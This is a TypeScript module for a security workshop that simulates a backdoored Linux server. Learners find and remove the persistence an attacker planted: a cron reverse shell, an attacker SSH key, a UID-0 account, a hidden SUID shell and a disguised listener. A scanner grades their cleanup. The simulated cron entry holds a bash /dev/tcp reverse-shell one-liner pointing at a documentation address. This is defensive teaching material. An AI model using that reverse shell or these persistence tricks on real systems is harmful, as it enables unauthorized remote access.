/**
 * Post 08: the finale box, simulated. Outputs were captured from the workshop's own image (images/box/Dockerfile) run with
 * the platform's flags; `scan()` mirrors the kit's scanner (lh scan_user), checked against its real verdicts in the tests.
 * The attacker address is the documentation one (203.0.113.9), not the kit's.
 */

export type Box = {
  cron: string[] // files in /etc/cron.d
  keys: ('admin' | 'attacker')[] // lines in /root/.ssh/authorized_keys, in order
  keysFile: boolean
  uid0: string[] // accounts with UID 0, /etc/passwd order
  suid: string[] // files with the SUID bit, find order
  hidden: boolean // /var/tmp/.X11-cache/dbus-launch exists
  listener: 'up' | 'zombie' | 'gone'
  restarted: boolean
}

const SHELL = '/var/tmp/.X11-cache/dbus-launch'
const SUID_SYSTEM = ['/usr/lib/openssh/ssh-keysign', '/usr/bin/umount', '/usr/bin/gpasswd', '/usr/bin/passwd', '/usr/bin/chfn', '/usr/bin/su', '/usr/bin/chsh', '/usr/bin/newgrp', '/usr/bin/mount', '/usr/bin/sudo']
export const START: Box = {
  cron: ['e2scrub_all', 'sys-maintenance', 'tmp-cleanup'],
  keys: ['admin', 'attacker'],
  keysFile: true,
  uid0: ['root', 'sysbackup'],
  suid: [SHELL, ...SUID_SYSTEM],
  hidden: true,
  listener: 'up',
  restarted: false,
}

export const CRON_TEXT: Record<string, string> = {
  e2scrub_all: '30 3 * * 0 root test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron\n10 3 * * * root test -e /run/systemd/system || SERVICE_MODE=1 /sbin/e2scrub_all -A -r',
  'sys-maintenance': "SHELL=/bin/bash\n*/5 * * * * root /bin/bash -c 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1'",
  'tmp-cleanup': '# rotate and clean temp files\n17 3 * * * root find /tmp -type f -mtime +7 -delete',
}
const KEY = { admin: 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI… admin@lighthouse', attacker: 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI… x@kali' }
const PASSWD = { root: 'root:x:0:0:root:/root:/bin/bash', sysbackup: 'sysbackup:x:0:0:System Backup:/root:/bin/bash' } as Record<string, string>
const AUTH_LOG = `Nov 25 02:14:07 lighthouse-prod sshd[811]: Accepted password for admin from 203.0.113.9 port 50122 ssh2
Nov 25 02:16:41 lighthouse-prod sudo:    admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/bash
Nov 25 02:19:03 lighthouse-prod useradd[902]: new user: name=sysbackup, UID=0, GID=0, home=/root, shell=/bin/bash
Nov 25 02:21:55 lighthouse-prod CRON[915]: (root) RELOAD (/etc/cron.d/sys-maintenance)`

/** What finding commands reveal, so their removal actions can be offered. */
export type Topic = 'cron' | 'keys' | 'users' | 'suid' | 'net' | 'procs' | 'log'
export type Look = { cmd: string; topic: Topic }
export const LOOKS: Look[] = [
  { cmd: 'cat /var/log/auth.log', topic: 'log' },
  { cmd: 'crontab -l', topic: 'cron' },
  { cmd: 'ls /etc/cron.d', topic: 'cron' },
  { cmd: 'head /etc/cron.d/*', topic: 'cron' },
  { cmd: 'cat /root/.ssh/authorized_keys', topic: 'keys' },
  { cmd: "awk -F: '$3 == 0' /etc/passwd", topic: 'users' },
  { cmd: 'find / -perm -4000 -type f 2>/dev/null', topic: 'suid' },
  { cmd: 'ls -la /var/tmp/.X11-cache/', topic: 'suid' },
  { cmd: 'ss -tlnp', topic: 'net' },
  { cmd: 'ps aux', topic: 'procs' },
  { cmd: 'ps -o pid,ppid,comm,args -p 10', topic: 'procs' },
]

function psAux(b: Box): string {
  const rows = [
    'USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND',
    'root           1  0.2  0.0   1064   728 ?        Ss   14:47   0:00 /sbin/docker-init -- /usr/local/sbin/lighthouse-prod-init',
    'root           7  0.0  0.0   2704  1504 ?        S    14:47   0:00 sleep infinity',
  ]
  if (b.listener === 'up') rows.push('root          10  0.1  0.0  15488 10936 ?        S    14:47   0:00 [kworker/0:2] -')
  if (b.listener === 'zombie') rows.push('root          10  0.0  0.0      0     0 ?        Z    14:47   0:00 [python3] <defunct>')
  rows.push(b.restarted ? 'root           9  0.0  0.0   4332  3328 pts/0    Ss   14:51   0:00 bash' : 'root          12  0.0  0.0   4588  3840 pts/0    Ss   14:50   0:00 bash')
  rows.push(`root          ${b.restarted ? 15 : 74}  0.0  0.0   7900  4056 pts/0    R+   14:51   0:00 ps aux`)
  return rows.join('\n')
}

export function look(b: Box, cmd: string): string {
  switch (cmd) {
    case 'cat /var/log/auth.log': return AUTH_LOG
    case 'crontab -l': return 'no crontab for root'
    case 'ls /etc/cron.d': return b.cron.join('\n')
    case 'head /etc/cron.d/*': return b.cron.length ? b.cron.map((f) => `==> /etc/cron.d/${f} <==\n${CRON_TEXT[f]}`).join('\n\n') : "head: cannot open '/etc/cron.d/*' for reading: No such file or directory"
    case 'cat /root/.ssh/authorized_keys': return b.keysFile ? b.keys.map((k) => KEY[k]).join('\n') : 'cat: /root/.ssh/authorized_keys: No such file or directory'
    case "awk -F: '$3 == 0' /etc/passwd": return b.uid0.map((u) => PASSWD[u]).join('\n')
    case 'find / -perm -4000 -type f 2>/dev/null': return b.suid.join('\n')
    case 'ls -la /var/tmp/.X11-cache/':
      if (!b.hidden) return "ls: cannot access '/var/tmp/.X11-cache/': No such file or directory"
      return `total 1424\ndrwxr-xr-x 2 root root    4096 Dec 19 14:47 .\ndrwxrwxrwt 1 root root    4096 Dec 19 14:47 ..\n-rw${b.suid.includes(SHELL) ? 's' : 'x'}r-xr-x 1 root root 1446024 Dec 19 14:47 dbus-launch`
    case 'ss -tlnp': return 'State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process' + (b.listener === 'up' ? '\nLISTEN 0      5            0.0.0.0:4444      0.0.0.0:*    users:(("python3",pid=10,fd=3))' : '')
    case 'ps aux': return psAux(b)
    case 'ps -o pid,ppid,comm,args -p 10':
      return '    PID    PPID COMMAND         COMMAND' + (b.listener === 'up' ? '\n     10       7 python3         [kworker/0:2] -' : b.listener === 'zombie' ? '\n     10       7 python3 <defunct> [python3] <defunct>' : '')
  }
  return `bash: ${cmd.split(' ')[0]}: not available in this simulation`
}

/** Removal commands, offered once their topic was looked at. */
export function fixes(b: Box, seen: Set<Topic>): string[] {
  const out: string[] = []
  if (seen.has('cron')) { for (const f of b.cron) out.push(`rm /etc/cron.d/${f}`); if (b.cron.length > 1) out.push('rm /etc/cron.d/*') }
  if (seen.has('keys') && b.keysFile) { for (const k of b.keys) out.push(`sed -i '/${k === 'admin' ? 'admin@lighthouse' : 'x@kali'}$/d' /root/.ssh/authorized_keys`); out.push('rm /root/.ssh/authorized_keys') }
  if (seen.has('users')) for (const u of b.uid0) out.push(`userdel -f ${u}`)
  if (seen.has('suid')) { for (const p of b.suid) out.push(`chmod u-s ${p}`); if (b.hidden) out.push('rm -r /var/tmp/.X11-cache') }
  if (seen.has('net') || seen.has('procs')) { if (b.listener === 'up') out.push('kill 10'); if (seen.has('procs')) out.push('kill 7', 'kill 1') }
  return out
}

export type Result = { box: Box; out: string; note?: string }
export function run(b: Box, cmd: string): Result {
  const box: Box = { ...b, cron: [...b.cron], keys: [...b.keys], uid0: [...b.uid0], suid: [...b.suid] }
  let m: RegExpMatchArray | null
  if (cmd === 'rm /etc/cron.d/*') { box.cron = []; return { box, out: '' } }
  if ((m = cmd.match(/^rm \/etc\/cron\.d\/(\S+)$/))) { box.cron = box.cron.filter((f) => f !== m![1]); return { box, out: '' } }
  if (cmd === 'rm /root/.ssh/authorized_keys') { box.keys = []; box.keysFile = false; return { box, out: '' } }
  if ((m = cmd.match(/^sed -i '\/(admin@lighthouse|x@kali)\$\/d' \/root\/\.ssh\/authorized_keys$/))) { const who = m[1] === 'x@kali' ? 'attacker' : 'admin'; box.keys = box.keys.filter((k) => k !== who); return { box, out: '' } }
  if ((m = cmd.match(/^userdel -f (\S+)$/))) {
    if (!box.uid0.includes(m[1])) return { box, out: `userdel: user '${m[1]}' does not exist` }
    box.uid0 = box.uid0.filter((u) => u !== m![1])
    return { box, out: `userdel: user ${m[1]} is currently used by process 1`, note: m[1] === 'root' ? 'That removed root itself. Every account with UID 0 is root to the kernel, so userdel warns about process 1 either way and goes ahead.' : 'The warning is because every UID-0 account is "used" by root\'s processes. The account is gone anyway.' }
  }
  if ((m = cmd.match(/^chmod u-s (\S+)$/))) { box.suid = box.suid.filter((p) => p !== m![1]); return { box, out: '' } }
  if (cmd === 'rm -r /var/tmp/.X11-cache') { box.hidden = false; box.suid = box.suid.filter((p) => p !== SHELL); return { box, out: '' } }
  if (cmd === 'kill 10') {
    if (box.listener !== 'up') return { box, out: 'bash: kill: (10) - No such process' }
    box.listener = 'zombie'
    return { box, out: '', note: 'The port is free. PID 10 stays as a <defunct> zombie: its parent, sleep, never collects children. Harmless.' }
  }
  if (cmd === 'kill 7' || cmd === 'kill 1') {
    box.listener = 'gone'; box.restarted = true
    return { box, out: '[connection closed: the server restarted]', note: 'You killed the box\'s main process, so the container stopped and its restart policy started it again. The listener did not come back: it only starts on first boot. On a real server, that would just be luck.' }
  }
  return { box, out: `bash: ${cmd}: not available in this simulation` }
}

export type Check = { id: string; ok: boolean; msg: string }
/** Mirrors the kit's scanner: it reads files and /proc from the host, never runs anything inside the box. */
export function scan(b: Box): Check[] {
  const cron = { ok: !b.cron.includes('sys-maintenance'), msg: '' }
  cron.msg = cron.ok ? 'no job calls home' : 'a scheduled job still calls the attacker'
  const key = !b.keys.includes('attacker')
  const user = !b.uid0.some((u) => u !== 'root')
  const suid = !(b.hidden && b.suid.includes(SHELL))
  const proc = b.listener !== 'up'
  const intact: [string, boolean][] = [['root account', b.uid0.includes('root')], ["admin's key", b.keys.includes('admin')], ['legit cron job', b.cron.includes('tmp-cleanup')], ['passwd still SUID', b.suid.includes('/usr/bin/passwd')]]
  const five = cron.ok && key && user && suid && proc
  const broken = intact.filter(([, ok]) => !ok).map(([n]) => n)
  return [
    { id: 'fx-cron', ...cron },
    { id: 'fx-key', ok: key, msg: key ? 'attacker key removed' : "the attacker's key is still authorized" },
    { id: 'fx-user', ok: user, msg: user ? 'only root has UID 0' : 'another account still has UID 0' },
    { id: 'fx-suid', ok: suid, msg: suid ? 'SUID shell neutralized' : 'the SUID shell is still there' },
    { id: 'fx-proc', ok: proc, msg: proc ? "nothing listens on the attacker's port" : 'something still listens for the attacker' },
    { id: 'fx-clean', ok: five && !broken.length, msg: five && !broken.length ? 'clean and healthy' : broken.length ? `you broke: ${broken.join(', ')}` : 'backdoors remain' },
  ]
}
